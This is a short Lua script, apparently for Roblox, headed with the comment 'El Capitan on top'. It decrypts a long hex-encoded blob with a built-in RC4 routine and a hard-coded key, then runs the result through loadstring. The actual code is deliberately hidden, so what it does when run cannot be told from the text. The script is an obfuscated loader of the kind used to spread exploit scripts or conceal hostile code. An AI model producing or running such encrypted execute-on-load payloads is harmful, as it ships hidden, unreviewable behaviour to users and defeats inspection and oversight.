--[[ ⚓ El Capitan on top ]]
local k="357962ea2907d4dcc74da0e0e88f801ee70cff3269a6130efa7b2ede51b655aa"
local d="df83c93d2e257ab7cb05f8fad957fa64dd21e26b84b1ca4ab1434faed73afbb8d25e29e95433604ffd6fcf18333605167904581e4cb51fc451538520e1cace84d50a91e4fb9cc5752d79df514db1c3ecf39b61feccec8299fc066d6b21819ada8c8df6dcc49fe8e1fdb1c6b60cb7324cdfc3ddf695a7de42236c882098499d08b04d454c3375da2d27caf53b765ec4b673a48bf80c03d637243e2db7b3ccce9cdc3a0bb14b5da09946fbdfe8cf61eaa1cfbae4f922b1ef14fc2982c2c3cdeb4cee2e33abe8bddb7571b5f1fcf15832de6e777242b02a1a73eedc0762caebd744f14fa58b53b57506ad6f6d459c34389e50176fe9ffa9dd3bad6b9a9af6f1375e6b2d662fb47398faa1c98015f877683e04bdf4b700775c81772df5068e1a445f1e828c44582d6e2c193b5799afb2c5004b3fe3a64f2b60909e1cf6200acc9ea77f04e7cc2f0942898cc31cc18fadd2add185d38899f07513e50cc7f9931488e759049c5841e8f9151c081cb80f47632d5c0a5f7d0ff6d68e4ad5f84a10b654db0b7331a32c765ae97cc37d4bd3fdd71d2a667d810d7abff32b9bb3761c4aa89efac9fd741b6bfe81c59b6b39a2472579ee2b20ed7f7cdd989a6197ea7a3de2a1606fb1c2680c35aed9d70387d18f627276d219bffb061a79b0d100b5e21a9d93e36ce0"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
